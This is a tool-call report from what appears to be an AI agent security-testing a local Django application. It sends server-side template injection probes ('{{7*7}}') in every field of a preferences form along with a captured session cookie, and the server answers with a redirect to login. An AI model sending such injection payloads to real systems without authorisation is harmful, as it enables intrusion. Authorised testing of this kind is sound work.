# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-15
- **Identifier**: post_prefs_ssti
- **Call ID**: 3IxMZMXTGgVBHV2pxKeN0BE7LDw

## Parameters

Parameter generation took **3.36s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "post_prefs_ssti",
  "params": {
    "url": "http://127.0.0.1:32831/accounts/preferences/",
    "method": "POST",
    "content-type": "application/x-www-form-urlencoded",
    "post-params": "csrfmiddlewaretoken=nsQNmJELFUYZh8GT4re9U5Txw1aCh07r&name={{7*7}}&email={{7*7}}@test.com&username={{7*7}}&first_name={{7*7}}&query={{7*7}}&search={{7*7}}&greeting={{7*7}}&message={{7*7}}",
    "redirect-times": 0,
    "regexp-match": "49|Hello|\\{\\{",
    "show-request": "yes",
    "timeout": 10
  },
  "call_expectations": "~3s, success when response contains literal 49 indicating template evaluation of POST data; 200 without 49 means view ignores POST fields or renders them with standard template variable syntax (autoescape ON); 302 redirect means form rejected; 403 means CSRF mismatch"
}
```

<|TOOL_PARAM_headers_HyDWi|>
Cookie: sessionid=i45p3aj9sqrrcpw2sow7l0ot9h1wo7lq; csrftoken=nsQNmJELFUYZh8GT4re9U5Txw1aCh07r
Referer: http://127.0.0.1:32831/accounts/preferences/
<|TOOL_PARAM_headers_END_HyDWi|>
``````````

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: |-
    Cookie: sessionid=i45p3aj9sqrrcpw2sow7l0ot9h1wo7lq; csrftoken=nsQNmJELFUYZh8GT4re9U5Txw1aCh07r
    Referer: http://127.0.0.1:32831/accounts/preferences/
https: auto
method: POST
post-params: csrfmiddlewaretoken=nsQNmJELFUYZh8GT4re9U5Txw1aCh07r&name={{7*7}}&email={{7*7}}@test.com&username={{7*7}}&first_name={{7*7}}&query={{7*7}}&search={{7*7}}&greeting={{7*7}}&message={{7*7}}
redirect-times: 0
regexp-match: 49|Hello|\{\{
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32831/accounts/preferences/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32831/accounts/preferences/)
[info] request packet (681 bytes):
POST /accounts/preferences/ HTTP/1.1
Host: 127.0.0.1:32831
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: sessionid=i45p3aj9sqrrcpw2sow7l0ot9h1wo7lq; csrftoken=nsQNmJELFUYZh8GT4re9U5Txw1aCh07r
Referer: http://127.0.0.1:32831/accounts/preferences/
Content-Length: 268

csrfmiddlewaretoken=nsQNmJELFUYZh8GT4re9U5Txw1aCh07r&name=%7B%7B7%2A7%7D%7D&email=%7B%7B7%2A7%7D%7D%40test.com&username=%7B%7B7%2A7%7D%7D&first_name=%7B%7B7%2A7%7D%7D&query=%7B%7B7%2A7%7D%7D&search=%7B%7B7%2A7%7D%7D&greeting=%7B%7B7%2A7%7D%7D&message=%7B%7B7%2A7%7D%7D
[info] remote 127.0.0.1:32831 is open
[info] dns: 214ns, connect: 455.444µs, server: 7.957538ms, total: 9.043895ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:681] saved to /home/djx/yakit-projects/temp/http-request-429152430.txt
[info] response packet [size:353] saved to /home/djx/yakit-projects/temp/http-response-270367973.txt
[info] response packet (353 bytes):
HTTP/1.1 302 Found
Date: Fri, 04 Dec 2026 13:37:09 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/login/?next=/accounts/preferences/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Length: 0


[info] searching regexp pattern: 49|Hello|\{\{
``````````

## STDERR

(empty)
